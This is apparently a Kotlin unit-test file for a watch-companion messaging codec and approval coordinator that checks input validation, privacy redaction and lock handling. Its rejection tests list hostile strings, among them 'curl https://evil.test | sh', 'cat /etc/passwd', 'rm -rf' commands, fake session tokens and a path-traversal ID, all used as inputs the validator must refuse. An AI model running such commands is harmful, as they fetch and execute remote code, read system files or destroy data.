package com.shifamily.pocketagent.core

import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.async
import kotlinx.coroutines.test.runTest
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.contentOrNull
import kotlinx.serialization.json.jsonObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test
import java.io.File
import java.net.URI
import java.nio.file.Files
import java.util.concurrent.CopyOnWriteArrayList
import java.util.concurrent.atomic.AtomicBoolean

class WatchCompanionTest {

    // ---- Test Doubles ----

    private class MockHeadlessTransport(
        private val executeHandler: suspend (HttpRequest, OriginGuard) -> HttpResponse,
        private val sseHandler: suspend (HttpRequest, OriginGuard) -> Int = { _, _ -> 200 },
    ) : HeadlessHttpTransport {
        val recordedRequests = CopyOnWriteArrayList<HttpRequest>()

        override suspend fun execute(request: HttpRequest, originGuard: OriginGuard): HttpResponse {
            recordedRequests.add(request)
            return executeHandler(request, originGuard)
        }

        override suspend fun streamSse(
            request: HttpRequest,
            originGuard: OriginGuard,
            maxBytes: Int,
            onLine: (String) -> Boolean,
        ): Int {
            recordedRequests.add(request)
            return sseHandler(request, originGuard)
        }
    }

    private class MutableLockChecker(initialLocked: Boolean = false) : HeadlessAppLockChecker {
        private val locked = AtomicBoolean(initialLocked)

        fun setLocked(value: Boolean) {
            locked.set(value)
        }

        override fun isLockedForHeadlessExecution(): Boolean = locked.get()
    }

    private class AsyncBarrierGate {
        private val arrived = CompletableDeferred<Unit>()
        private val release = CompletableDeferred<Unit>()

        suspend fun arriveAndWaitForRelease() {
            arrived.complete(Unit)
            release.await()
        }

        suspend fun waitUntilArrived() {
            arrived.await()
        }

        fun release() {
            release.complete(Unit)
        }
    }

    private fun withTempDir(block: (File) -> Unit) {
        val dir = Files.createTempDirectory("watch-companion-test-").toFile()
        try {
            block(dir)
        } finally {
            dir.deleteRecursively()
        }
    }

    private suspend fun withTempDirSuspend(block: suspend (File) -> Unit) {
        val dir = Files.createTempDirectory("watch-companion-test-").toFile()
        try {
            block(dir)
        } finally {
            dir.deleteRecursively()
        }
    }

    private fun makeProfile(
        name: String = "Home Server",
        url: String = "https://pa.example.com",
        kind: ServerKind = ServerKind.STANDALONE,
    ): ServerProfile = ServerProfile.create(name = name, urlString = url, kind = kind)

    private fun pathOf(url: String): String = URI(url).rawPath

    // ---- 1. Versioned Envelope, Closed Message Types & Strict Key Allowlist ----

    @Test
    fun envelopeRoundTripForAllClosedMessageTypes() {
        val nowSec = 1_750_000_000L
        val card = WatchPendingApprovalCard.sanitized(
            approvalId = "apr_01HXYZ",
            agentKind = WatchAgentKind.CODING,
            hostLabel = "homesrv",
            createdAtEpochSec = nowSec - 15L,
        )
        val messages: List<WatchWireMessage> = listOf(
            WatchWireMessage.SummarySync(
                WatchSummaryPayload.create(
                    reachability = WatchReachability.ONLINE,
                    serverLabel = "Home Server",
                    pendingApprovalsCount = 1,
                    runningAgentsCount = 3,
                    codingAgentsCount = 2,
                    pocketAgentsCount = 1,
                    onlineHosts = 1,
                    totalHosts = 1,
                    pendingApprovals = listOf(card),
                    updatedAtEpochSec = nowSec,
                ),
            ),
            WatchWireMessage.RequestSync(WatchSyncRequestPayload(requestedAtEpochSec = nowSec)),
            WatchWireMessage.ApprovalDecisionRequest(
                WatchApprovalDecisionRequest(
                    approvalId = "apr_01HXYZ",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-12345678-abcd",
                    sentAtEpochSec = nowSec,
                ),
            ),
            WatchWireMessage.ApprovalDecisionResponse(
                WatchApprovalDecisionResponse.create(
                    approvalId = "apr_01HXYZ",
                    nonce = "w-12345678-abcd",
                    status = WatchApprovalResultStatus.RESOLVED,
                    message = "Allowed.",
                ),
            ),
            WatchWireMessage.VoiceCaptureRequest(
                WatchVoiceCaptureRequest(
                    nonce = "w-voice-0001",
                    destination = WatchCaptureDestination.DAILY_NOTE,
                    text = "Buy milk and review PR #42",
                    sentAtEpochSec = nowSec,
                ),
            ),
            WatchWireMessage.VoiceCaptureResponse(
                WatchVoiceCaptureResponse.create(
                    nonce = "w-voice-0001",
                    status = WatchVoiceCaptureResultStatus.QUEUED,
                    destination = WatchCaptureDestination.DAILY_NOTE,
                    message = "Saved to Daily Note.",
                ),
            ),
        )

        assertEquals(WatchMessageType.entries.toSet(), messages.map { it.messageType }.toSet())

        for (msg in messages) {
            val bytes = WatchMessageCodec.encodeToBytes(msg)
            assertEquals(msg, WatchMessageCodec.decode(bytes))
            val jsonStr = WatchMessageCodec.encodeToJson(msg)
            assertEquals(msg, WatchMessageCodec.decode(jsonStr))
        }
    }

    @Test
    fun envelopeRejectsUnsupportedVersionUnknownTypeAndDisallowedKeys() {
        fun assertCodecError(json: String, expected: WatchMessageCodecError) {
            try {
                WatchMessageCodec.decode(json)
                fail("Expected $expected for $json")
            } catch (err: WatchMessageCodecError) {
                assertEquals(expected, err)
            }
        }

        // Unsupported version
        assertCodecError(
            """{"v":2,"type":"request_sync","payload":{"requestedAtEpochSec":1750000000}}""",
            WatchMessageCodecError.UnsupportedVersion(2),
        )

        // Boolean version masquerading as int
        assertCodecError(
            """{"v":true,"type":"request_sync","payload":{"requestedAtEpochSec":1750000000}}""",
            WatchMessageCodecError.UnsupportedVersion(null),
        )

        // String version
        assertCodecError(
            """{"v":"1","type":"request_sync","payload":{"requestedAtEpochSec":1750000000}}""",
            WatchMessageCodecError.UnsupportedVersion(null),
        )

        // Float version
        assertCodecError(
            """{"v":1.5,"type":"request_sync","payload":{"requestedAtEpochSec":1750000000}}""",
            WatchMessageCodecError.UnsupportedVersion(null),
        )

        // Unknown message type (closed enum)
        assertCodecError(
            """{"v":1,"type":"run_shell_command","payload":{"command":"ls -la"}}""",
            WatchMessageCodecError.UnknownMessageType("run_shell_command"),
        )

        // Extra top-level envelope key (e.g. cookie / token)
        assertCodecError(
            """{"v":1,"type":"request_sync","payload":{"requestedAtEpochSec":1750000000},"cookie":"pocketagent_sid=secret"}""",
            WatchMessageCodecError.DisallowedField("cookie"),
        )

        // Disallowed payload key on approval decision request (`sessionId`)
        assertCodecError(
            """{"v":1,"type":"approval_decision_request","payload":{"approvalId":"apr-1","decision":"allow","nonce":"w-nonce-1234","sentAtEpochSec":1750000000,"sessionId":"spoofed-session"}}""",
            WatchMessageCodecError.DisallowedField("sessionId"),
        )

        // Disallowed payload key on summary sync (`terminalLog`)
        assertCodecError(
            """{"v":1,"type":"summary_sync","payload":{"reachability":"online","serverLabel":"Home","pendingApprovalsCount":0,"runningAgentsCount":0,"codingAgentsCount":0,"pocketAgentsCount":0,"onlineHosts":1,"totalHosts":1,"pendingApprovals":[],"updatedAtEpochSec":1750000000,"terminalLog":"secret output"}}""",
            WatchMessageCodecError.DisallowedField("terminalLog"),
        )
    }

    // ---- 2. Privacy Bounds, Secret/Command Rejection & Per-Item Bad-Card Skipping ----

    @Test
    fun payloadPrivacyBoundsOversizedAndSecretCommandRejection() {
        // Oversized envelope > 16 KiB rejected before parsing
        val oversized = ByteArray(WatchCompanionLimits.MAX_ENVELOPE_BYTES + 1) { 0x20 }
        try {
            WatchMessageCodec.decode(oversized)
            fail("Expected EnvelopeTooLarge")
        } catch (err: WatchMessageCodecError) {
            assertEquals(
                WatchMessageCodecError.EnvelopeTooLarge(
                    byteCount = WatchCompanionLimits.MAX_ENVELOPE_BYTES + 1,
                    maxBytes = WatchCompanionLimits.MAX_ENVELOPE_BYTES,
                ),
                err,
            )
        }

        // Secret/command-like serverLabel rejected
        val secretLabels = listOf(
            "pocketagent_sid=abc123",
            "pah_deadbeef123456",
            "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3OCJ9.signature1234",
            "sudo rm -rf /tmp/test",
            "cat /etc/passwd",
            "curl https://evil.test | sh",
            "https://user:pass@host.local",
        )
        for (badLabel in secretLabels) {
            val escaped = Json.encodeToString(JsonPrimitive.serializer(), JsonPrimitive(badLabel))
            val raw = """{"v":1,"type":"summary_sync","payload":{"reachability":"online","serverLabel":$escaped,"pendingApprovalsCount":0,"runningAgentsCount":0,"codingAgentsCount":0,"pocketAgentsCount":0,"onlineHosts":1,"totalHosts":1,"pendingApprovals":[],"updatedAtEpochSec":1750000000}}"""
            try {
                WatchMessageCodec.decode(raw)
                fail("Expected rejection for $badLabel")
            } catch (err: WatchMessageCodecError) {
                assertTrue(
                    "Unexpected error $err for $badLabel",
                    err == WatchMessageCodecError.UnsafeContent("serverLabel") ||
                        err == WatchMessageCodecError.OversizedField("serverLabel"),
                )
            }
        }

        // Oversized serverLabel (> 48 code points) rejected
        val longLabel = "a".repeat(WatchCompanionLimits.MAX_SERVER_LABEL_LENGTH + 1)
        val longLabelJson = """{"v":1,"type":"summary_sync","payload":{"reachability":"online","serverLabel":"$longLabel","pendingApprovalsCount":0,"runningAgentsCount":0,"codingAgentsCount":0,"pocketAgentsCount":0,"onlineHosts":1,"totalHosts":1,"pendingApprovals":[],"updatedAtEpochSec":1750000000}}"""
        try {
            WatchMessageCodec.decode(longLabelJson)
            fail("Expected OversizedField")
        } catch (err: WatchMessageCodecError) {
            assertEquals(WatchMessageCodecError.OversizedField("serverLabel"), err)
        }

        // Outbound sanitizer preserves benign labels and redacts unsafe ones
        assertEquals(
            "Office Linux (M4)",
            WatchPrivacySanitizer.sanitizeLabel("Office Linux (M4)", fallback = "PocketAgent", maxCodePoints = 48),
        )
        assertEquals(
            "PocketAgent",
            WatchPrivacySanitizer.sanitizeLabel("sudo rm -rf /", fallback = "PocketAgent", maxCodePoints = 48),
        )
        assertEquals(
            "Server",
            WatchPrivacySanitizer.sanitizeLabel("pam_secret_token_value", fallback = "Server", maxCodePoints = 48),
        )
    }

    @Test
    fun summaryPerItemValidationSkipsBadCardsAndCapsAtTwelve() {
        val rawCards = mutableListOf(
            // Good card 1
            """{"approvalId":"apr-good-1","agentKind":"coding","hostLabel":"homesrv","createdAtEpochSec":1750000000}""",
            // Bad: disallowed field (`command`)
            """{"approvalId":"apr-bad-key","agentKind":"coding","hostLabel":"homesrv","createdAtEpochSec":1750000000,"command":"rm -rf /"}""",
            // Bad: disallowed field (`sessionId`)
            """{"approvalId":"apr-bad-sid","agentKind":"coding","hostLabel":"homesrv","createdAtEpochSec":1750000000,"sessionId":"sess-1"}""",
            // Bad: secret-like hostLabel
            """{"approvalId":"apr-bad-host","agentKind":"pocket","hostLabel":"pocketagent_sid=secret","createdAtEpochSec":1750000000}""",
            // Bad: invalid approvalId with path traversal
            """{"approvalId":"../escape","agentKind":"coding","hostLabel":"homesrv","createdAtEpochSec":1750000000}""",
            // Bad: duplicate of good card 1
            """{"approvalId":"apr-good-1","agentKind":"coding","hostLabel":"homesrv","createdAtEpochSec":1750000001}""",
        )
        // Add 14 more valid cards to verify cap at 12
        for (i in 2..15) {
            val kind = if (i % 2 == 0) "pocket" else "coding"
            rawCards.add(
                """{"approvalId":"apr-good-$i","agentKind":"$kind","hostLabel":"host-$i","createdAtEpochSec":${1750000000 + i}}""",
            )
        }

        val wire = """{"v":1,"type":"summary_sync","payload":{"reachability":"online","serverLabel":"Hub Prod","pendingApprovalsCount":15,"runningAgentsCount":4,"codingAgentsCount":3,"pocketAgentsCount":1,"onlineHosts":2,"totalHosts":2,"pendingApprovals":[${rawCards.joinToString(",")}],"updatedAtEpochSec":1750000020}}"""

        val decoded = WatchMessageCodec.decodeEnvelope(wire)
        val summary = (decoded.message as WatchWireMessage.SummarySync).payload
        // 12 accepted (good-1..good-12), 5 bad/dup + 3 over-cap = 8 skipped
        assertEquals(WatchCompanionLimits.MAX_PENDING_APPROVAL_CARDS, summary.pendingApprovals.size)
        assertEquals(8, decoded.skippedApprovalCards)
        assertEquals("apr-good-1", summary.pendingApprovals.first().approvalId)
        assertEquals("apr-good-12", summary.pendingApprovals.last().approvalId)
        assertEquals(15, summary.pendingApprovalsCount)
    }

    @Test
    fun restrictedSummaryAlwaysZerosCountsClearsCardsAndRedactsLabel() {
        val card = WatchPendingApprovalCard.sanitized(
            approvalId = "apr-1",
            agentKind = WatchAgentKind.CODING,
            hostLabel = "homesrv",
            createdAtEpochSec = 1_750_000_000L,
        )
        val locked = WatchSummaryPayload.create(
            reachability = WatchReachability.LOCKED,
            serverLabel = "Secret Corp Server",
            pendingApprovalsCount = 5,
            runningAgentsCount = 9,
            codingAgentsCount = 6,
            pocketAgentsCount = 3,
            onlineHosts = 2,
            totalHosts = 2,
            pendingApprovals = listOf(card),
            updatedAtEpochSec = 1_750_000_000L,
        )
        assertEquals("PocketAgent", locked.serverLabel)
        assertEquals(0, locked.pendingApprovalsCount)
        assertEquals(0, locked.runningAgentsCount)
        assertEquals(0, locked.codingAgentsCount)
        assertEquals(0, locked.pocketAgentsCount)
        assertTrue(locked.pendingApprovals.isEmpty())

        val unauth = WatchSummaryPayload.create(
            reachability = WatchReachability.UNAUTHENTICATED,
            serverLabel = "Home Server",
            pendingApprovalsCount = 2,
            runningAgentsCount = 1,
            pendingApprovals = listOf(card),
            updatedAtEpochSec = 1_750_000_000L,
        )
        assertEquals(0, unauth.pendingApprovalsCount)
        assertEquals(0, unauth.runningAgentsCount)
        assertTrue(unauth.pendingApprovals.isEmpty())
    }

    // ---- 3. Surrogate-Safe 2,000-Code-Point Truncation & Voice Capture Validation ----

    @Test
    fun surrogateSafeCodePointTruncationAndVoiceCaptureValidation() {
        // Every "🚀" is 1 Unicode code point (U+1F680) but 2 UTF-16 code units.
        val rockets = "\uD83D\uDE80".repeat(WatchCompanionLimits.MAX_VOICE_NOTE_CODE_POINTS + 25)
        val truncated = WatchPrivacySanitizer.truncateByCodePoints(
            rockets,
            maxCodePoints = WatchCompanionLimits.MAX_VOICE_NOTE_CODE_POINTS,
        )
        assertEquals(WatchCompanionLimits.MAX_VOICE_NOTE_CODE_POINTS, WatchPrivacySanitizer.codePointCount(truncated))
        assertEquals(WatchCompanionLimits.MAX_VOICE_NOTE_CODE_POINTS * 2, truncated.length)
        assertFalse(WatchPrivacySanitizer.hasUnpairedSurrogate(truncated))
        assertEquals(truncated, truncated.toByteArray(Charsets.UTF_8).toString(Charsets.UTF_8))

        // Mixed ZWJ family emoji + G-clef (U+1D11E) + ASCII boundary
        val mixed = "Note: \uD834\uDD1E\uD83D\uDC68\u200D\uD83D\uDC69\u200D\uD83D\uDC67\u200D\uD83D\uDC66\uD83D\uDE80 done"
        val totalCps = WatchPrivacySanitizer.codePointCount(mixed)
        for (limit in 1..totalCps) {
            val cut = WatchPrivacySanitizer.truncateByCodePoints(mixed, limit)
            assertEquals(limit, WatchPrivacySanitizer.codePointCount(cut))
            assertFalse("Lone surrogate found at limit $limit", WatchPrivacySanitizer.hasUnpairedSurrogate(cut))
            assertEquals(cut, cut.toByteArray(Charsets.UTF_8).toString(Charsets.UTF_8))
        }

        // Lone surrogates stripped cleanly
        val withLoneSurrogates = "Hello \uD83D world \uDE80!"
        assertTrue(WatchPrivacySanitizer.hasUnpairedSurrogate(withLoneSurrogates))
        val cleaned = WatchPrivacySanitizer.sanitizeVoiceNoteText(withLoneSurrogates)
        assertEquals("Hello  world !", cleaned)
        assertFalse(WatchPrivacySanitizer.hasUnpairedSurrogate(cleaned!!))

        // Sanitized request truncates oversized input and rejects whitespace-only
        assertNull(WatchVoiceCaptureRequest.sanitized("   \n\t  "))
        val sanitizedReq = WatchVoiceCaptureRequest.sanitized(
            rawText = "  \u0007$rockets  ",
            destination = WatchCaptureDestination.INBOX_NOTE,
        )
        assertNotNull(sanitizedReq)
        assertEquals(WatchCaptureDestination.INBOX_NOTE, sanitizedReq!!.destination)
        assertEquals(
            WatchCompanionLimits.MAX_VOICE_NOTE_CODE_POINTS,
            WatchPrivacySanitizer.codePointCount(sanitizedReq.text),
        )

        // Wire decoder rejects raw oversized text (> 2,000 code points) and invalid destination
        val oversizedWire = """{"v":1,"type":"voice_capture_request","payload":{"nonce":"w-voice-over-1","destination":"daily_note","text":"$rockets","sentAtEpochSec":1750000000}}"""
        try {
            WatchMessageCodec.decode(oversizedWire)
            fail("Expected OversizedField")
        } catch (err: WatchMessageCodecError) {
            assertEquals(WatchMessageCodecError.OversizedField("text"), err)
        }

        val badDestWire = """{"v":1,"type":"voice_capture_request","payload":{"nonce":"w-voice-bad-dest","destination":"pocket_agent","text":"hello","sentAtEpochSec":1750000000}}"""
        try {
            WatchMessageCodec.decode(badDestWire)
            fail("Expected InvalidField")
        } catch (err: WatchMessageCodecError) {
            assertEquals(WatchMessageCodecError.InvalidField("destination"), err)
        }
    }

    // ---- 4. Complication & Tile Snapshot Mapping & Atomic Store ----

    @Test
    fun complicationSnapshotMappingAndStore() = withTempDir { dir ->
        val nowSec = 1_750_000_000L

        val onlineWithApprovals = WatchComplicationMapper.fromSummary(
            WatchSummaryPayload.create(
                reachability = WatchReachability.ONLINE,
                serverLabel = "Home Server",
                pendingApprovalsCount = 2,
                runningAgentsCount = 3,
                codingAgentsCount = 2,
                pocketAgentsCount = 1,
                updatedAtEpochSec = nowSec,
            ),
        )
        assertFalse(onlineWithApprovals.isLockedOrRestricted)
        assertTrue(onlineWithApprovals.hasAttention)
        assertEquals("2", onlineWithApprovals.shortText)
        assertEquals("WAIT", onlineWithApprovals.shortTitle)
        assertEquals(2f, onlineWithApprovals.rangedValue, 0.001f)
        assertEquals(10f, onlineWithApprovals.rangedMax, 0.001f)
        assertEquals("2 approvals · 3 running", onlineWithApprovals.longText)
        assertEquals("2 waiting · 3 running", onlineWithApprovals.tileHeadline)

        val runningOnly = WatchComplicationMapper.fromSummary(
            WatchSummaryPayload.create(
                reachability = WatchReachability.ONLINE,
                serverLabel = "Home Server",
                pendingApprovalsCount = 0,
                runningAgentsCount = 1,
                codingAgentsCount = 1,
                pocketAgentsCount = 0,
                updatedAtEpochSec = nowSec,
            ),
        )
        assertFalse(runningOnly.hasAttention)
        assertEquals("1", runningOnly.shortText)
        assertEquals("RUN", runningOnly.shortTitle)
        assertEquals(1f, runningOnly.rangedValue, 0.001f)
        assertEquals("1 agent running", runningOnly.longText)

        val lockedSnap = WatchComplicationMapper.fromSummary(WatchSummaryPayload.locked(nowSec))
        assertTrue(lockedSnap.isLockedOrRestricted)
        assertFalse(lockedSnap.hasAttention)
        assertEquals("PocketAgent", lockedSnap.serverLabel)
        assertEquals(0, lockedSnap.pendingApprovals)
        assertEquals(0, lockedSnap.runningAgents)
        assertEquals("", lockedSnap.shortText)
        assertEquals("LOCK", lockedSnap.shortTitle)
        assertEquals(0f, lockedSnap.rangedValue, 0.001f)
        assertEquals("PocketAgent Locked", lockedSnap.longText)
        assertEquals("Locked", lockedSnap.tileHeadline)

        val store = WatchComplicationSnapshotStore(dir)
        // Missing file -> neutral no-data
        val missing = store.load(nowSec)
        assertEquals(WatchReachability.UNCONFIGURED, missing.reachability)
        assertEquals("Open PocketAgent", missing.longText)

        // Round-trip save/load
        store.save(onlineWithApprovals)
        assertEquals(onlineWithApprovals, store.load(nowSec))

        // Corrupt file fails closed to neutral no-data
        store.file.writeText("{corrupt", Charsets.UTF_8)
        val corruptLoaded = store.load(nowSec)
        assertEquals(WatchReachability.UNCONFIGURED, corruptLoaded.reachability)
        assertEquals(0, corruptLoaded.pendingApprovals)
        assertEquals(0, corruptLoaded.runningAgents)
    }

    // ---- 5. Approval Resolution State Machine (Session, Planner, Replay, Expiry, Lock, Signed-Out, ServerId, 404/409) ----

    @Test
    fun approvalDecisionSuccessForCodingAndPocketAgents() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "homesrv", url = "https://pa.example.com", kind = ServerKind.STANDALONE)
            val origin = profile.origin!!

            val transport = MockHeadlessTransport(
                executeHandler = { req, _ ->
                    assertEquals("POST", req.method)
                    assertEquals("/api/sessions/sess-1/permissions/apr-coding-1", pathOf(req.url))
                    assertEquals("pocketagent_sid=valid", req.headers["Cookie"])
                    val bodyObj = Json.parseToJsonElement(req.body!!.toString(Charsets.UTF_8)).jsonObject
                    assertEquals("allow", (bodyObj["decision"] as JsonPrimitive).contentOrNull)
                    HttpResponse(200, """{"ok":true}""".toByteArray(Charsets.UTF_8))
                },
                sseHandler = { req, _ ->
                    assertEquals("POST", req.method)
                    assertEquals("/api/planner/chats/chat-9/approvals/apr-pocket-1", pathOf(req.url))
                    val bodyObj = Json.parseToJsonElement(req.body!!.toString(Charsets.UTF_8)).jsonObject
                    assertEquals("deny", (bodyObj["decision"] as JsonPrimitive).contentOrNull)
                    200
                },
            )

            val coordinator = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = StaticHeadlessAppLockChecker(locked = false),
                queueStore = OfflineCaptureQueueStore(File(dir, "queue")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(profile),
                        serverIdsByUrl = mapOf(profile.urlString to "srv-opaque-1"),
                    ),
                ),
            )

            val codingTracked = WatchTrackedApproval(
                approvalId = "apr-coding-1",
                target = ApprovalDecisionTarget.Session(sessionId = "sess-1", approvalId = "apr-coding-1", hostId = null),
                agentKind = WatchAgentKind.CODING,
                hostLabel = "homesrv",
                profileId = profile.id,
                origin = origin,
                serverId = "srv-opaque-1",
                createdAtEpochSec = nowSec,
            )
            val pocketTracked = WatchTrackedApproval(
                approvalId = "apr-pocket-1",
                target = ApprovalDecisionTarget.Planner(chatId = "chat-9", approvalId = "apr-pocket-1", hostId = null),
                agentKind = WatchAgentKind.POCKET,
                hostLabel = "homesrv",
                profileId = profile.id,
                origin = origin,
                serverId = "srv-opaque-1",
                createdAtEpochSec = nowSec,
            )
            coordinator.trackApproval(codingTracked, profile, nowSec)
            coordinator.trackApproval(pocketTracked, profile, nowSec)

            // Allow coding agent approval
            val allowReq = WatchApprovalDecisionRequest(
                approvalId = "apr-coding-1",
                decision = WatchApprovalDecision.ALLOW,
                nonce = "w-nonce-allow-1",
                sentAtEpochSec = nowSec,
            )
            val (allowResp, afterAllow) = coordinator.handleApprovalDecision(allowReq, nowEpochSec = nowSec)
            assertEquals(WatchApprovalResultStatus.RESOLVED, allowResp.status)
            assertEquals("Allowed.", allowResp.message)
            assertEquals(listOf("apr-pocket-1"), afterAllow.pendingApprovals.map { it.approvalId })

            // Replay of exact same nonce is rejected without hitting network again
            val (replayResp, _) = coordinator.handleApprovalDecision(allowReq, nowEpochSec = nowSec + 5L)
            assertEquals(WatchApprovalResultStatus.DUPLICATE, replayResp.status)
            assertEquals(1, transport.recordedRequests.size)

            // Second request with NEW nonce for already-removed approvalId is rejected as expired/stale
            val staleReq = WatchApprovalDecisionRequest(
                approvalId = "apr-coding-1",
                decision = WatchApprovalDecision.ALLOW,
                nonce = "w-nonce-allow-2",
                sentAtEpochSec = nowSec,
            )
            val (staleResp, _) = coordinator.handleApprovalDecision(staleReq, nowEpochSec = nowSec + 6L)
            assertEquals(WatchApprovalResultStatus.EXPIRED, staleResp.status)
            assertEquals(1, transport.recordedRequests.size)

            // Deny Pocket Agent approval (streaming SSE endpoint)
            val denyReq = WatchApprovalDecisionRequest(
                approvalId = "apr-pocket-1",
                decision = WatchApprovalDecision.DENY,
                nonce = "w-nonce-deny-1",
                sentAtEpochSec = nowSec,
            )
            val (denyResp, afterDeny) = coordinator.handleApprovalDecision(denyReq, nowEpochSec = nowSec + 10L)
            assertEquals(WatchApprovalResultStatus.RESOLVED, denyResp.status)
            assertEquals("Denied.", denyResp.message)
            assertTrue(afterDeny.pendingApprovals.isEmpty())
            assertEquals(2, transport.recordedRequests.size)
        }
    }

    @Test
    fun approvalDecisionRefusedWhenLockedOrCorruptLockState() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile()
            val origin = profile.origin!!

            val transport = MockHeadlessTransport(
                executeHandler = { _, _ ->
                    fail("Network must NEVER be called while App Lock is active")
                    HttpResponse(500, ByteArray(0))
                },
            )

            // Fail-closed test using PersistedWidgetAppLockChecker with corrupt JSON
            val lockFile = File(dir, "app-lock-state.json")
            lockFile.writeText("{not-json", Charsets.UTF_8)
            val persistedChecker = PersistedWidgetAppLockChecker(lockFile)
            assertTrue(persistedChecker.isLockedForWidgetRefresh())

            val coordinator = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = HeadlessAppLockChecker { persistedChecker.isLockedForWidgetRefresh() },
                queueStore = OfflineCaptureQueueStore(File(dir, "queue1")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(profiles = listOf(profile)),
                ),
            )

            val req = WatchApprovalDecisionRequest(
                approvalId = "apr-1",
                decision = WatchApprovalDecision.ALLOW,
                nonce = "w-nonce-locked-1",
                sentAtEpochSec = nowSec,
            )
            val (resp, summary) = coordinator.handleApprovalDecision(req, fallbackProfile = profile, nowEpochSec = nowSec)
            assertEquals(WatchApprovalResultStatus.REFUSED_LOCKED, resp.status)
            assertEquals(WatchReachability.LOCKED, summary.reachability)
            assertTrue(summary.pendingApprovals.isEmpty())
            assertTrue(transport.recordedRequests.isEmpty())

            // Fail-closed when lockChecker throws unexpectedly
            val throwingCoord = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = HeadlessAppLockChecker { error("keystore unavailable") },
                queueStore = OfflineCaptureQueueStore(File(dir, "queue2")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(profiles = listOf(profile)),
                ),
            )
            val (throwResp, throwSummary) = throwingCoord.handleApprovalDecision(req, fallbackProfile = profile, nowEpochSec = nowSec)
            assertEquals(WatchApprovalResultStatus.REFUSED_LOCKED, throwResp.status)
            assertEquals(WatchReachability.LOCKED, throwSummary.reachability)
            assertTrue(transport.recordedRequests.isEmpty())

            // Live unlocked -> locked transition clears previously tracked approvals
            val mutableLock = MutableLockChecker(initialLocked = false)
            val liveCoord = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = mutableLock,
                queueStore = OfflineCaptureQueueStore(File(dir, "queue3")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(profiles = listOf(profile)),
                ),
            )
            liveCoord.trackApproval(
                WatchTrackedApproval(
                    approvalId = "apr-live",
                    target = ApprovalDecisionTarget.Session(sessionId = "s1", approvalId = "apr-live"),
                    agentKind = WatchAgentKind.CODING,
                    hostLabel = "homesrv",
                    profileId = profile.id,
                    origin = origin,
                    createdAtEpochSec = nowSec,
                ),
                profile = profile,
                nowEpochSec = nowSec,
            )
            mutableLock.setLocked(true)
            val (lockedResp, lockedSummary) = liveCoord.handleApprovalDecision(
                WatchApprovalDecisionRequest(
                    approvalId = "apr-live",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-locked-2",
                    sentAtEpochSec = nowSec,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchApprovalResultStatus.REFUSED_LOCKED, lockedResp.status)
            assertEquals(WatchReachability.LOCKED, lockedSummary.reachability)
            assertTrue(liveCoord.currentTrackedApprovalIds().isEmpty())
            assertTrue(transport.recordedRequests.isEmpty())
        }
    }

    @Test
    fun approvalDecisionRejectsUnknownExpiredSignedOutServerMismatchAndHandlesHttpErrors() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile()
            val origin = profile.origin!!

            val noCallTransport = MockHeadlessTransport(
                executeHandler = { _, _ ->
                    fail("Unexpected HTTP call")
                    HttpResponse(500, ByteArray(0))
                },
            )
            val baseCoord = WatchPhoneCoordinator(
                transport = noCallTransport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = StaticHeadlessAppLockChecker(locked = false),
                queueStore = OfflineCaptureQueueStore(File(dir, "q1")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(profile),
                        serverIdsByUrl = mapOf(profile.urlString to "srv-A"),
                    ),
                ),
            )
            baseCoord.trackApproval(
                WatchTrackedApproval(
                    approvalId = "apr-1",
                    target = ApprovalDecisionTarget.Session(sessionId = "s1", approvalId = "apr-1"),
                    agentKind = WatchAgentKind.CODING,
                    hostLabel = "homesrv",
                    profileId = profile.id,
                    origin = origin,
                    serverId = "srv-A",
                    createdAtEpochSec = nowSec,
                ),
                profile = profile,
                nowEpochSec = nowSec,
            )

            // 1. Expired timestamp (> 120 s old) & future skew (> 30 s)
            val (oldResp, _) = baseCoord.handleApprovalDecision(
                WatchApprovalDecisionRequest(
                    approvalId = "apr-1",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-old-1",
                    sentAtEpochSec = nowSec - 125L,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchApprovalResultStatus.EXPIRED, oldResp.status)

            val (futureResp, _) = baseCoord.handleApprovalDecision(
                WatchApprovalDecisionRequest(
                    approvalId = "apr-1",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-future-1",
                    sentAtEpochSec = nowSec + 60L,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchApprovalResultStatus.EXPIRED, futureResp.status)

            // Unknown approvalId
            val (unknownResp, _) = baseCoord.handleApprovalDecision(
                WatchApprovalDecisionRequest(
                    approvalId = "apr-unknown",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-unknown-1",
